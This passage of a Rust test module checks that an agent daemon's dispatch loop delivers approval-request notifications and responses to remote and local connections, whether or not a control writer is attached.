            // else: gateway's PRE-fix admission shape -- spawn, never attached.

            // The "client": writes the three requests and collects every frame it reads back,
            // on ITS OWN thread -- never `&mut server`, so joining it does not fight
            // `thread::scope`'s own borrow rules the way joining a `dispatch_loop` thread
            // would (a `ScopedJoinHandle`'s captured borrows stay alive for this WHOLE
            // `thread::scope` call, not merely until `.join()`, so `dispatch_loop` runs
            // directly below on this closure's own thread instead, and this is the thread
            // that gets spawned in its place).
            let client = scope.spawn(move || -> Vec<ServerMessage> {
                let mut client_writer = client_write;
                let mut client_reader = std::io::BufReader::new(client_read);
                client_writer
                    .write_all(initialize_line(1).as_bytes())
                    .expect("write initialize");
                client_writer
                    .write_all(
                        line(
                            2,
                            Request::CreateSession {
                                cwd: cwd.to_string_lossy().into_owned(),
                                model: "one-shot-bash".to_string(),
                                parent: None,
                                forked_from: None,
                            },
                        )
                        .as_bytes(),
                    )
                    .expect("write create_session");

                // Unbounded here is fine: the two requests above are the only thing that can
                // produce a `Response` this early, so an EOF always means the connection ended
                // before dispatch got that far, which is not a shape either test below expects
                // (and `dispatch_loop` is about to start running concurrently, on the caller's
                // own thread, below).
                let mut frames = Vec::new();
                let session = loop {
                    let mut l = String::new();
                    let n = client_reader
                        .read_line(&mut l)
                        .expect("read from a live connection");
                    assert!(
                        n > 0,
                        "connection closed before session/create was answered"
                    );
                    let msg: ServerMessage = serde_json::from_str(l.trim())
                        .unwrap_or_else(|e| panic!("bad frame {l:?}: {e}"));
                    let session = match &msg {
                        ServerMessage::Response(r) => match &r.outcome {
                            Outcome::Result(Response::SessionCreated { summary }) => {
                                Some(summary.id.clone())
                            }
                            _ => None,
                        },
                        _ => None,
                    };
                    frames.push(msg);
                    if let Some(session) = session {
                        break session;
                    }
                };

                // Plan Task 6 (Ruling A4, spec §1.5): `request_approval` now broadcasts
                // `approval/request` to the session's SUBSCRIBERS, not unconditionally to
                // whichever connection `attach_control_writer` wired up — subscribing is what
                // gives this connection anywhere to receive the notification below, on EITHER
                // branch (with or without `attach_control_writer`; see the two tests' own docs
                // for why that call no longer decides this connection's approval delivery at
                // all).
                client_writer
                    .write_all(
                        line(
                            3,
                            Request::Subscribe {
                                session: session.clone(),
                                from_seq: Seq(0),
                            },
                        )
                        .as_bytes(),
                    )
                    .expect("write subscribe");
                loop {
                    let mut l = String::new();
                    let n = client_reader
                        .read_line(&mut l)
                        .expect("read from a live connection");
                    assert!(
                        n > 0,
                        "connection closed before stream/subscribe was answered"
                    );
                    let msg: ServerMessage = serde_json::from_str(l.trim())
                        .unwrap_or_else(|e| panic!("bad frame {l:?}: {e}"));
                    let subscribed = matches!(
                        &msg,
                        ServerMessage::Response(r)
                            if matches!(&r.outcome, Outcome::Result(Response::Subscribed { .. }))
                    );
                    frames.push(msg);
                    if subscribed {
                        break;
                    }
                }

                client_writer
                    .write_all(
                        line(
                            4,
                            Request::SubmitTurn {
                                session,
                                content: vec![ContentBlock::text("run date")],
                                effort: None,
                                skills: vec![],
                            },
                        )
                        .as_bytes(),
                    )
                    .expect("write submit_turn");
                // Deliberately NOT dropped here (plan Task 5, spec §1.8): this connection is
                // the ONLY one in this rig, so an EOF now would be the WHOLE connection set
                // going idle — a real, honest disconnect that would correctly end the turn
                // before the approval round trip this test wants to observe. `client_writer`
                // drops with this closure once the bounded read loop below finishes, which is
                // late enough that it can no longer race the notification either test is
                // looking for.

                // Bounded, not `read_line`'s own unbounded block (this is defect 6's exact
                // lesson, applied here too): pre-fix, the writer thread that would carry an
                // `ApprovalRequest` notification is still alive and still parked forever on
                // `frame_rx.recv()` -- dispatch panicked before ever reaching `frame_tx.send`,
                // so nothing ever closes this end and an unbounded read would hang exactly
                // like the real daemon does. Read on a further, throwaway thread instead and
                // bound the wait with `recv_timeout` from here.
                let (frame_tx, frame_rx) = mpsc::channel::<ServerMessage>();
                std::thread::spawn(move || {
                    loop {
                        let mut l = String::new();
                        match client_reader.read_line(&mut l) {
                            Ok(0) | Err(_) => return,
                            Ok(_) => {
                                let Ok(msg) = serde_json::from_str::<ServerMessage>(l.trim())
                                else {
                                    continue;
                                };
                                if frame_tx.send(msg).is_err() {
                                    return;
                                }
                            }
                        }
                    }
                });
                let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
                loop {
                    let remaining = deadline.saturating_duration_since(std::time::Instant::now());
                    if remaining.is_zero() {
                        break;
                    }
                    match frame_rx.recv_timeout(remaining) {
                        Ok(msg) => frames.push(msg),
                        Err(_) => break,
                    }
                }
                frames
            });

            // Runs directly on this closure's own thread (never a nested `scope.spawn`) so
            // that `server` is an ordinary, sequential `&mut` borrow here: usable again for
            // the cleanup calls below the moment this call returns, panic or not.
            let dispatch_result = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                dispatch_loop(&mut server, &pending)
            }));

            let frames = client
                .join()
                .expect("the client thread itself must not panic");

            // However this turn ended -- cleanly, or via the very panic this helper exists to
            // provoke -- release every clone of this connection's writer sender that only
            // `serve`'s own `TeardownOnDrop` guard would normally release for it (above in
            // this same file): a panic inside `handle_inbound` never reaches the `Disconnected`
            // already queued behind the frame that triggered it, so `Connections` keeps its
            // own registration (and this connection's writer clone with it) forever, and — for
            // the `attach: true` case — so does `Server`'s own `local_writer`/`ControlInbox`.
            // Without releasing both here, `spawn_connection`'s writer thread would never see
            // its channel's last `Sender` drop, never exit, and the `std::thread::scope` this
            // function opened would block forever waiting for it, regardless of which branch
            // below this reaches. Mirrors `TeardownOnDrop::drop`'s own two calls exactly (this
            // file, above) — this helper just makes them explicit rather than RAII, since it
            // drives `dispatch_loop` directly instead of through `serve`.
            server.detach_control_writer();
            server.handle_inbound(Inbound::Disconnected {
                connection: ConnectionId::FIRST_REMOTE,
            });

            match dispatch_result {
                Ok(_) => Ok(frames),
                Err(payload) => Err(payload
                    .downcast_ref::<&str>()
                    .map(|s| s.to_string())
                    .or_else(|| payload.downcast_ref::<String>().cloned())
                    .unwrap_or_else(|| "panic payload was not a string".to_string())),
            }
        })
    }

    /// **UPDATED by plan Task 6 (spec §1.5's per-connection `send_to`), strengthened rather
    /// than weakened.** Originally (round 3A packet, defect 1, probes A/B) this pinned that
    /// `spawn_connection` + `dispatch_loop` with no `attach_control_writer` call -- exactly
    /// `gateway::Listener::run`'s pre-fix admission shape -- panicked the dispatch thread the
    /// instant this turn's `bash date` call asked for approval: `ControlInbox`'s single
    /// `writer` field carried EVERY connection's mid-turn acks back then, so a REMOTE
    /// connection's approval request could only ever reach the wire through that ONE slot,
    /// which nothing but `attach_control_writer` ever populated.
    ///
    /// Task 6 deletes that failure mode structurally, not by accident: `ControlInbox::send_to`
    /// now routes a non-`LOCAL` connection's frames through ITS OWN entry in the turn-scoped
    /// `Connections` share -- populated automatically by the real `Inbound::Connected`
    /// `spawn_connection` already sends, independent of `attach_control_writer`, which is now
    /// `ConnectionId::LOCAL`'s own dedicated slot and nobody else's (see `ControlInbox::writer`'s
    /// own doc). `FIRST_REMOTE` here IS a gateway-shaped connection, never `LOCAL`, so it was
    /// never reachable through `attach_control_writer` to begin with post-Task-6 -- the ONE
    /// remaining precondition is Ruling A4's own (subscribed to the session, which
    /// `run_one_simulated_admission` now does for both branches). This test now pins the
    /// strengthened property directly: the approval request reaches this connection
    /// EITHER way, proving `attach_control_writer` no longer gates it at all.
    #[test]
    fn gateway_shaped_admission_without_attach_control_writer_still_serves_the_approval_request() {
        let frames = run_one_simulated_admission(false).expect(
            "spawn_connection + dispatch_loop must not panic for a REMOTE connection even \
             without attach_control_writer -- plan Task 6 routes it through its own \
             `Connections` entry instead, which `attach_control_writer` was never the source \
             of",
        );
        assert!(
            frames.iter().any(|m| matches!(
                m,
                ServerMessage::Notification(n)
                    if matches!(n.notification, Notification::ApprovalRequest { .. })
            )),
            "expected an ApprovalRequest notification to reach a subscribed REMOTE connection \
             even with no control writer ever attached: {frames:?}"
        );
    }

    /// **The fix (round 3A packet, defect 1, probe C), kept as the `attach: true` sibling of
    /// the strengthened test above.** `gateway::Listener::run`'s actual (fixed) admission shape
    /// -- `attach_control_writer` called right after `spawn_connection` -- also delivers the
    /// approval notification, exactly as production does. Post-Task-6 this call is redundant
    /// for a REMOTE connection's OWN delivery (its sibling test above proves the notification
    /// reaches it either way), but asserting it here too costs nothing and keeps this pair
    /// symmetric with the real admission code path.
    #[test]
    fn gateway_shaped_admission_with_attach_control_writer_serves_the_approval_request() {
        let frames = run_one_simulated_admission(true).expect(
            "spawn_connection + dispatch_loop must not panic once the control writer is attached",
        );
        assert!(
            frames.iter().any(|m| matches!(
                m,
                ServerMessage::Notification(n)
                    if matches!(n.notification, Notification::ApprovalRequest { .. })
            )),
            "expected an ApprovalRequest notification to reach the client once the control \
             writer is attached; got: {frames:?}"
        );
    }

    /// **Fix 6b pin (round 3B adversarial review 2026-08-28): the remaining `pub`-API-shaped
    /// hole in this defect's family — LOCAL, not REMOTE.** The two tests above closed the case
    /// where a controls-bearing server's MID-TURN ACK channel was never attached (round 3A).
    /// This is the DIFFERENT case `Connections::writer_of`'s own doc calls out: `LOCAL` never
    /// gets a `Connections` registry entry at all, so its ordinary RESPONSES route through
    /// `Server::local_writer` — set only by `attach_control_writer`. Before this fix
    /// (`Server::handle_inbound`'s `Inbound::Connected` arm, `dispatch.rs`), driving LOCAL over
    /// this exact rig with no `attach_control_writer` call produced 0 frames: the request was
    /// still fully PROCESSED (the handshake really did complete — a second `initialize` sent
    /// over this same rig would answer "already completed", not `NotInitialized`) but every
    /// response was silently dropped. `serve` itself never reproduces this — it always calls
    /// `attach_control_writer` right after `spawn_connection` — this test drives the same
    /// public primitives `serve` is built from directly, deliberately skipping that call, which
    /// is exactly what a caller following only `spawn_connection`'s own doc (and nothing else)
    /// would do.
    #[test]
    fn local_via_the_public_seam_without_attach_control_writer_still_gets_its_response() {
        let mut server = test_server();
        let pending = AtomicUsize::new(0);
        std::thread::scope(|scope| {
            let inbound_tx = server.inbound_sender();
            let mut local = spawn_rig_connection(scope, &inbound_tx, &pending, ConnectionId::LOCAL);
            // Deliberately NOT calling `server.attach_control_writer(..)` — the misuse under
            // test.
            let dispatch = scope.spawn(move || dispatch_loop(&mut server, &pending));

            local.send(&initialize_line(1));
            local.sink.wait_for_flushes(1);
            match &response_of(&local.frames()[0]).outcome {
                Outcome::Result(Response::Initialized { .. }) => {}
                other => panic!(
                    "expected Initialized delivered over the public seam with no \
                     attach_control_writer call, got {other:?} -- Fix 6b \
                     (Server::handle_inbound now wires local_writer itself when it processes \
                     LOCAL's own Connected frame) must have regressed"
                ),
            }

            drop(local.input);
            dispatch
                .join()
                .expect("dispatch_loop must not panic")
                .expect("dispatch_loop must return Ok once LOCAL disconnects");
        });
    }
}
